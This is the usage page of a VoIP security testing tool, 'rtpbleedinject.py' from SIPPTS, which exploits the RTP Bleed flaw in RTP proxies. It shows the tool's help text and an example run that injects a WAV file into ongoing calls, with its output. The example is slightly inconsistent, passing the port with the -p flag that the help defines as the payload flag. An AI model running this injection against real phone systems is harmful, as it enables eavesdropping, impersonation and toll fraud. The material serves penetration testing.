# Usage #
```
$ python3 rtpbleedinject.py -h

usage: rtpbleedinject.py [-h] -i IPADDR -r PORT [-p PAYLOAD] -f FILE

☎️  SIPPTS BY 🅿 🅴 🅿 🅴 🅻 🆄 🆇

█████████████████████████████████████████████████████████████████████████████████████████
█▄─▄▄▀█─▄─▄─█▄─▄▄─███▄─▄─▀█▄─▄███▄─▄▄─█▄─▄▄─█▄─▄▄▀███▄─▄█▄─▀█▄─▄███▄─▄█▄─▄▄─█─▄▄▄─█─▄─▄─█
██─▄─▄███─████─▄▄▄████─▄─▀██─██▀██─▄█▀██─▄█▀██─██─████─███─█▄▀─██─▄█─███─▄█▀█─███▀███─███
▀▄▄▀▄▄▀▀▄▄▄▀▀▄▄▄▀▀▀▀▀▄▄▄▄▀▀▄▄▄▄▄▀▄▄▄▄▄▀▄▄▄▄▄▀▄▄▄▄▀▀▀▀▄▄▄▀▄▄▄▀▀▄▄▀▄▄▄▀▀▀▄▄▄▄▄▀▄▄▄▄▄▀▀▄▄▄▀▀

💾 https://github.com/Pepelux/sippts
🐦 https://twitter.com/pepeluxx

 -= Exploit the RTP Bleed vulnerability sending RTP streams =-

options:
  -h, --help                     show this help message and exit
  -i IPADDR, --ip IPADDR         Target IP address
  -r PORT, --remote_port PORT    Port number to inject media
  -p PAYLOAD, --payload PAYLOAD  Codec payload (default: 0)
  -f FILE, --file FILE           Audio file (WAV) to inject


The RTP bleed Bug is a serious vulnerability in a number of RTP proxies. This weakness allows
malicious users to inject and receive RTP streams of ongoing calls without needing to be positioned
as man-in-the-middle. This may lead to eavesdropping of audio calls, impersonation and possibly cause
toll fraud by redirecting ongoing calls.

More info about the vulnerability: https://www.rtpbleed.com/

```

# Example #
```
$ python3 rtpbleedinject.py -i 192.168.1.1 -p 10070 -f audio.wav

[✓] Target IP: 192.168.1.1
[✓] Target port: 10070
[✓] Payload type: 0
[✓] WAV file audio.wav

[+] Reading WAV file ...
[+] Sending RTP packets to 192.168.1.1:10070 to obtain info about the streams
[-] Received 172 bytes from target port 10070 with seq number 1457
[-] Current Seq: 1457
[-] Current Timestamp: e11cb785
[-] SSRC: 0ba5415a
[-] Verssion: 8000
[+] Injecting RTP audio ...
[+] Sending packet 218416 of 477344 (version: 8000, seq: 1704, timestamp: e11e63a5, ssrc: 0ba5415a)
```